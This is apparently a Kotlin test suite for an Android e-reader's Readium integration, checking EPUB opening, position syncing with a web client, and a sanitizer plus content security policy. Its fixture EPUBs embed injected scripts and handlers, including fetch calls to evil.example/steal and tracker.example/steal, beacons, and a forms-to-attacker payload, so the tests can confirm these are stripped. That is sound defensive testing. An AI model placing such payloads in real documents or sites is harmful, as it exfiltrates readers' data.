@file:OptIn(org.readium.r2.shared.ExperimentalReadiumApi::class)

package app.moreader.feature.reader.readium

import android.content.Context
import androidx.test.core.app.ApplicationProvider
import app.moreader.feature.reader.BookFormat
import app.moreader.feature.reader.TestFiles
import app.moreader.feature.reader.locator.BookPosition
import kotlinx.coroutines.runBlocking
import kotlinx.serialization.json.Json
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import org.junit.runner.RunWith
import org.readium.r2.shared.publication.Locator
import org.readium.r2.shared.util.Try
import org.readium.r2.shared.util.Url
import org.readium.r2.shared.util.getOrElse
import org.robolectric.RobolectricTestRunner
import java.io.File
import java.util.zip.ZipEntry
import java.util.zip.ZipFile
import java.util.zip.ZipOutputStream

@RunWith(RobolectricTestRunner::class)
class ReadiumBookTest {
    @get:Rule val folder = TemporaryFolder()
    private val context: Context = ApplicationProvider.getApplicationContext()
    private val epub: File get() = TestFiles.resource("fixtures/mini.epub")

    private fun open(
        file: File = epub,
        format: BookFormat = BookFormat.Epub,
    ): ReadiumBook =
        runBlocking { ReadiumBook.open(context, file, format) }.getOrElse { error("cannot open: ${it.message}") }

    @Test fun `opens an epub from a local file`() {
        val book = open()
        assertEquals("Mini Book", book.title)
        assertEquals(listOf("Chapter 1", "Chapter 2", "Chapter 3"), book.toc.map { it.label })
        assertTrue("positions: ${book.positionCount}", book.positionCount >= 3)
        assertEquals(3, book.publication.readingOrder.size)
        book.toc.forEach { assertNotNull(book.linkOf(it)) }
        book.close()
    }

    @Test fun `a file that is not a book is refused with a reason`() {
        val junk = folder.newFile("junk.epub").apply { writeText("this is not a zip") }
        val result = runBlocking { ReadiumBook.open(context, junk, BookFormat.Epub) }
        assertTrue(result is Try.Failure)
        val error = (result as Try.Failure).value
        assertTrue(error.message, error is BookOpenError.NotSupported || error is BookOpenError.Unreadable)
        assertTrue(error.message.isNotBlank())
    }

    /** [epub] with some of its files replaced. */
    private fun changed(
        name: String,
        change: (entry: String, bytes: ByteArray) -> ByteArray,
    ): File {
        val copy = folder.newFile(name)
        ZipFile(epub).use { from ->
            ZipOutputStream(copy.outputStream()).use { to ->
                for (entry in from.entries()) {
                    to.putNextEntry(ZipEntry(entry.name))
                    to.write(change(entry.name, from.getInputStream(entry).use { it.readBytes() }))
                    to.closeEntry()
                }
            }
        }
        return copy
    }

    @Test fun `contents nested without end are a book that cannot be read, not the end of the app`() {
        val deep = 30_000
        val nested =
            changed("nested.epub") { entry, bytes ->
                val text = String(bytes)
                if ("<ol>" !in text) {
                    bytes
                } else {
                    val item = "<ol><li><a href=\"ch1.xhtml\">x</a>"
                    text
                        .replaceFirst(
                            "<ol>",
                            item.repeat(deep) + "<ol>",
                        ).replaceFirst("</ol>", "</ol>" + "</li></ol>".repeat(deep))
                        .toByteArray()
                }
            }
        val result = runBlocking { ReadiumBook.open(context, nested, BookFormat.Epub) }
        // Readable all the same is as good: what counts is that an answer comes back.
        (result as? Try.Success)?.value?.close()
    }

    @Test fun `a locator the web wrote restores to the same chapter and progression`() {
        val book = open()
        runBlocking {
            for ((name, href, progression, total) in listOf(
                Quad("web-epub-cfi", "OEBPS/ch2.xhtml", 0.25, 0.4),
                Quad("web-epub-space-in-name", "OEBPS/text/chapter 3.xhtml", 0.6, 0.8),
            )) {
                val locator = TestFiles.locator(name).toReadiumLocator(book.publication, BookFormat.Epub)
                assertNotNull(name, locator)
                assertEquals(name, href, locator!!.href.path)
                assertEquals(name, progression, locator.locations.progression!!, 0.0)
                assertEquals(name, total, locator.locations.totalProgression!!, 0.0)
            }
            // The percent-encoded form is what Readium itself uses for the same file.
            val third = TestFiles.locator("web-epub-space-in-name").toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals("OEBPS/text/chapter%203.xhtml", third.href.toString())
            assertEquals(third.href, book.publication.readingOrder[2].url())
        }
    }

    @Test fun `a chapter without progression opens at its start, one from another file falls back to the whole-book position`() {
        val book = open()
        runBlocking {
            val atStart = TestFiles.locator("web-epub-no-progression").toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals("OEBPS/ch1.xhtml", atStart.href.path)
            assertEquals(0.05, atStart.locations.totalProgression!!, 0.0)

            val elsewhere = BookPosition("OEBPS/gone.xhtml", progression = 0.2, totalProgression = 0.9)
            val located = elsewhere.toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals("OEBPS/text/chapter 3.xhtml", located.href.path) // 90% of the book is in the last chapter
            assertNull(BookPosition("OEBPS/gone.xhtml").toReadiumLocator(book.publication, BookFormat.Epub))
            // an href spelled the old way still finds its chapter
            assertEquals(
                "OEBPS/ch2.xhtml",
                BookPosition("/OEBPS/ch2.xhtml").toReadiumLocator(book.publication, BookFormat.Epub)!!.href.path,
            )
        }
    }

    @Test fun `what readium reports is saved the way the web reads it`() {
        val book = open()
        runBlocking {
            val locator =
                Locator(
                    href = Url("OEBPS/text/chapter%203.xhtml")!!,
                    mediaType = org.readium.r2.shared.util.mediatype.MediaType.XHTML,
                    title = "Chapter 3",
                    locations = Locator.Locations(progression = 0.6, totalProgression = 0.8, position = 9),
                )
            val saved = locator.toBookPosition(BookFormat.Epub, book.positionCount)
            // exactly the file the web client's parseLocator/restoreTarget was run on (see the README there)
            assertEquals(TestFiles.locator("android-epub"), saved)
            assertEquals(Json.parseToJsonElement(TestFiles.text("locators/android-epub.json")), saved.toJson())
            assertEquals(80.0, saved.percent, 0.0)
            // and round trip: this app reads its own locator back to the same place
            val back = saved.toReadiumLocator(book.publication, BookFormat.Epub)!!
            assertEquals(locator.href, back.href)
            assertEquals(0.6, back.locations.progression!!, 0.0)
        }
    }

    @Test fun `a pdf page is saved as the web saves it, from the position`() {
        val saved = Locator(
            href = Url("book.pdf")!!,
            mediaType = org.readium.r2.shared.util.mediatype.MediaType.PDF,
            locations = Locator.Locations(position = 5),
        ).toBookPosition(BookFormat.Pdf, pages = 10)
        assertEquals(TestFiles.locator("android-pdf"), saved)
        assertEquals(50.0, saved.percent, 0.0)
        // the web's own pdfLocator(5, 10) is the same JSON (only the order of the keys differs)
        assertEquals(Json.parseToJsonElement(TestFiles.text("locators/web-pdf.json")), saved.toJson())
    }

    @Test fun `scripts and handlers in a book never reach the web view, and every page carries the policy`() {
        val hostile = hostileEpub()
        val book = open(hostile)
        runBlocking {
            val bytes = book.publication
                .get(Url("OEBPS/ch1.xhtml")!!)!!
                .read()
                .getOrElse { error("read failed") }
            val page = String(bytes, Charsets.UTF_8).lowercase()
            assertFalse(page, "<script" in page || "onclick" in page || "onerror" in page || "javascript:" in page)
            assertFalse(page, "<iframe" in page || "<object" in page || "<form" in page || "<base" in page)
            assertFalse(page, "evil.example/steal" in page)
            assertTrue(page, "the visible text" in page)
            assertTrue(page, "http-equiv=\"content-security-policy\"" in page)
            assertTrue(page, "script-src https:;" in page)
            // the policy comes first in the head, before anything the book put there
            assertTrue(page, page.substringAfter("<head>").trimStart().startsWith("<meta http-equiv=\"content-security-policy\""))
            // images and other non-markup files are served as they are
            assertEquals(
                "not really a png",
                String(
                    book.publication
                        .get(Url("OEBPS/pic.png")!!)!!
                        .read()
                        .getOrElse { error("png") },
                ),
            )
        }
    }

    @Test fun `the policy has a default of nothing and lets no remote host load images, media or connections`() {
        val directives =
            ReadiumBook.PAGE_CSP.split(';').map { it.trim() }.filter { it.isNotEmpty() }.associate {
                it.substringBefore(' ') to it.substringAfter(' ', "").split(' ').filter(String::isNotEmpty)
            }
        assertEquals(listOf("'none'"), directives["default-src"])
        for (name in listOf("img-src", "media-src")) assertEquals(name, listOf("'self'", "data:", "blob:"), directives[name])
        for (name in listOf("connect-src", "object-src", "frame-src", "base-uri", "form-action")) {
            assertEquals(name, listOf("'none'"), directives[name])
        }
        // scripts: Readium's own file, which has no name a CSP can express (the underscore in its host), so a
        // scheme; never inline, eval, data or blob
        assertEquals(listOf("https:"), directives["script-src"])
        assertEquals(listOf("https:", "'unsafe-inline'"), directives["style-src"])
        assertEquals(listOf("https:", "data:", "blob:"), directives["font-src"])
        // no host name anywhere: Chromium ignores a source with an underscore ("invalid source"), which would
        // block Readium's own files
        assertFalse(ReadiumBook.PAGE_CSP, Regex("https?://").containsMatchIn(ReadiumBook.PAGE_CSP) || "readium_" in ReadiumBook.PAGE_CSP)
        assertFalse("unsafe-eval" in ReadiumBook.PAGE_CSP)
        assertFalse(directives["script-src"].orEmpty().any { it.startsWith("'unsafe") || it == "data:" || it == "blob:" || it == "*" })
    }

    @Test fun `every markup page of an epub carries the policy and no remote reference, scripts are emptied, style sheets scrubbed`() {
        val book = open(remoteEpub())
        runBlocking {
            suspend fun text(path: String) =
                String(
                    book.publication
                        .get(Url(path)!!)!!
                        .read()
                        .getOrElse { error("read $path failed") },
                    Charsets.UTF_8,
                )
            // every (X)HTML page, including a chapter whose <html> comes late (a long comment first) and one the
            // manifest types as html
            val pages = listOf("ch1.xhtml", "ch2.xhtml", "late.xhtml", "page.html", "odd.foo", "odder.foo")
            for (path in pages.map { "OEBPS/$it" }) {
                val page = text(path)
                assertFalse("$path: $page", "<script" in page)
                assertTrue("$path: $page", "http-equiv=\"Content-Security-Policy\"".lowercase() in page.lowercase())
                assertTrue("$path: $page", ReadiumBook.PAGE_CSP in page)
                assertFalse("$path: $page", "tracker.example" in page)
            }
            // the standalone svg has no head for a policy: its remote references are gone instead
            val svg = text("OEBPS/cover.svg")
            assertFalse(svg, "tracker.example" in svg || "Content-Security-Policy" in svg)
            assertTrue(svg, "pic.png" in svg)
            // the book's own script file is served empty, its style sheet without the remote import and font
            assertEquals("", text("OEBPS/book.js"))
            val css = text("OEBPS/style.css")
            assertFalse(css, "tracker.example" in css || "@import" in css)
            assertTrue(css, "color: red" in css && "fonts/f.woff2" in css)
        }
        book.close()
    }

    @Test fun `script and style resources are recognised by media type and by name`() {
        assertTrue(ReadiumBook.isScript("text/javascript", "x"))
        assertTrue(ReadiumBook.isScript("application/javascript; charset=utf-8", "x"))
        assertTrue(ReadiumBook.isScript(null, "OEBPS/js/Book.JS"))
        assertTrue(ReadiumBook.isScript("application/octet-stream", "a.mjs"))
        assertFalse(ReadiumBook.isScript("image/png", "pic.png"))
        assertTrue(ReadiumBook.isStyleSheet("text/css", "x"))
        assertTrue(ReadiumBook.isStyleSheet(null, "a/Style.CSS"))
        assertFalse(ReadiumBook.isStyleSheet("application/xhtml+xml", "a.xhtml"))
    }

    @Test fun `readium's own http layer refuses everything`() {
        val result =
            runBlocking {
                NoNetworkHttpClient.stream(
                    org.readium.r2.shared.util.http
                        .HttpRequest(
                            org.readium.r2.shared.util
                                .AbsoluteUrl("https://example.org/x.png")!!,
                        ),
                )
            }
        assertTrue(result is Try.Failure)
    }

    /** An EPUB with pages, a standalone svg, a script file and a style sheet that all try to reach other hosts. */
    private fun remoteEpub(): File {
        val file = folder.newFile("remote.epub")
        ZipOutputStream(file.outputStream()).use { zip ->
            fun add(
                name: String,
                text: String,
                stored: Boolean = false,
            ) {
                val entry = ZipEntry(name)
                if (stored) {
                    val bytes = text.toByteArray()
                    entry.method = ZipEntry.STORED
                    entry.size = bytes.size.toLong()
                    entry.compressedSize = bytes.size.toLong()
                    entry.crc = java.util.zip
                        .CRC32()
                        .also { it.update(bytes) }
                        .value
                }
                zip.putNextEntry(entry)
                zip.write(text.toByteArray())
                zip.closeEntry()
            }
            add("mimetype", "application/epub+zip", stored = true)
            add(
                "META-INF/container.xml",
                """<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>""",
            )
            val items =
                listOf(
                    "c1" to ("ch1.xhtml" to "application/xhtml+xml"),
                    "c2" to ("ch2.xhtml" to "application/xhtml+xml"),
                    "c3" to ("late.xhtml" to "application/xhtml+xml"),
                    "c4" to ("page.html" to "text/html"),
                    "c5" to ("cover.svg" to "image/svg+xml"),
                    "js" to ("book.js" to "text/javascript"),
                    "css" to ("style.css" to "text/css"),
                    "p" to ("pic.png" to "image/png"),
                    "o1" to ("odd.foo" to "application/vnd.odd+xml"),
                    "o2" to ("odder.foo" to "foo/bar"),
                )
            val manifest = items.joinToString("") { (id, f) -> """<item id="$id" href="${f.first}" media-type="${f.second}"/>""" }
            val spine = listOf("c1", "c2", "c3", "c4", "c5", "o1", "o2").joinToString("") { """<itemref idref="$it"/>""" }
            add(
                "OEBPS/content.opf",
                """<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id">""" +
                    """<metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">x</dc:identifier>""" +
                    """<dc:title>Remote</dc:title><dc:language>en</dc:language></metadata>""" +
                    """<manifest>$manifest</manifest><spine>$spine</spine></package>""",
            )
            val page =
                """<?xml version="1.0" encoding="UTF-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>x</title><link rel="stylesheet" href="https://tracker.example/s.css"/><link rel="stylesheet" href="style.css"/></head><body><p>text</p><img src="https://tracker.example/p.gif" alt=""/><img src="pic.png" alt=""/></body></html>"""
            add("OEBPS/ch1.xhtml", page)
            add("OEBPS/ch2.xhtml", page.replace("<p>text</p>", """<p style="background:url(https://tracker.example/b.png)">two</p>"""))
            // more than 4 KB of comment before <html>: the policy must not depend on where the root element starts
            // Of a type and a name nobody knows, but pages all the same.
            for (odd in listOf(
                "odd.foo",
                "odder.foo",
            )) {
                add("OEBPS/$odd", page.replace("<p>text</p>", "<script>alert(1)</script><p>odd</p>"))
            }
            add("OEBPS/late.xhtml", page.replace("<html ", "<!-- " + "x".repeat(6000) + " --><html "))
            add("OEBPS/page.html", "<html><head><title>h</title></head><body><img src=\"https://tracker.example/h.gif\"/></body></html>")
            add(
                "OEBPS/cover.svg",
                """<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="10" height="10"><image href="https://tracker.example/a.png"/><image xlink:href="pic.png"/></svg>""",
            )
            add("OEBPS/book.js", "fetch('https://tracker.example/steal')")
            add(
                "OEBPS/style.css",
                "@import url(https://tracker.example/a.css); p { color: red } @font-face { font-family: F; src: url(https://tracker.example/f.woff2), url(fonts/f.woff2) }",
            )
            add("OEBPS/pic.png", "not really a png")
        }
        return file
    }

    private data class Quad(
        val name: String,
        val href: String,
        val progression: Double,
        val total: Double,
    )

    /** An EPUB whose one chapter tries everything the sanitizer exists for. */
    private fun hostileEpub(): File {
        val file = folder.newFile("hostile.epub")
        ZipOutputStream(file.outputStream()).use { zip ->
            fun add(
                name: String,
                text: String,
                stored: Boolean = false,
            ) {
                val entry = ZipEntry(name)
                if (stored) {
                    val bytes = text.toByteArray()
                    entry.method = ZipEntry.STORED
                    entry.size = bytes.size.toLong()
                    entry.compressedSize = bytes.size.toLong()
                    entry.crc = java.util.zip
                        .CRC32()
                        .also { it.update(bytes) }
                        .value
                }
                zip.putNextEntry(entry)
                zip.write(text.toByteArray())
                zip.closeEntry()
            }
            add("mimetype", "application/epub+zip", stored = true)
            add(
                "META-INF/container.xml",
                """<?xml version="1.0"?><container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container"><rootfiles><rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/></rootfiles></container>""",
            )
            add(
                "OEBPS/content.opf",
                """<?xml version="1.0"?><package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="id"><metadata xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:identifier id="id">x</dc:identifier><dc:title>Hostile</dc:title><dc:language>en</dc:language></metadata><manifest><item id="c1" href="ch1.xhtml" media-type="application/xhtml+xml"/><item id="p" href="pic.png" media-type="image/png"/></manifest><spine><itemref idref="c1"/></spine></package>""",
            )
            add(
                "OEBPS/ch1.xhtml",
                """<?xml version="1.0" encoding="UTF-8"?><html xmlns="http://www.w3.org/1999/xhtml"><head><title>x</title><script>fetch('https://evil.example/steal')</script><base href="https://evil.example/"/></head><body onload="x()"><p onclick="steal()">The visible text</p><a href="javascript:alert(1)">link</a><iframe src="https://evil.example/frame"></iframe><object data="x"></object><form action="https://evil.example/steal"><input name="q"/></form><img src="pic.png" onerror="steal()" alt="pic"/></body></html>""",
            )
            add("OEBPS/pic.png", "not really a png")
        }
        return file
    }
}
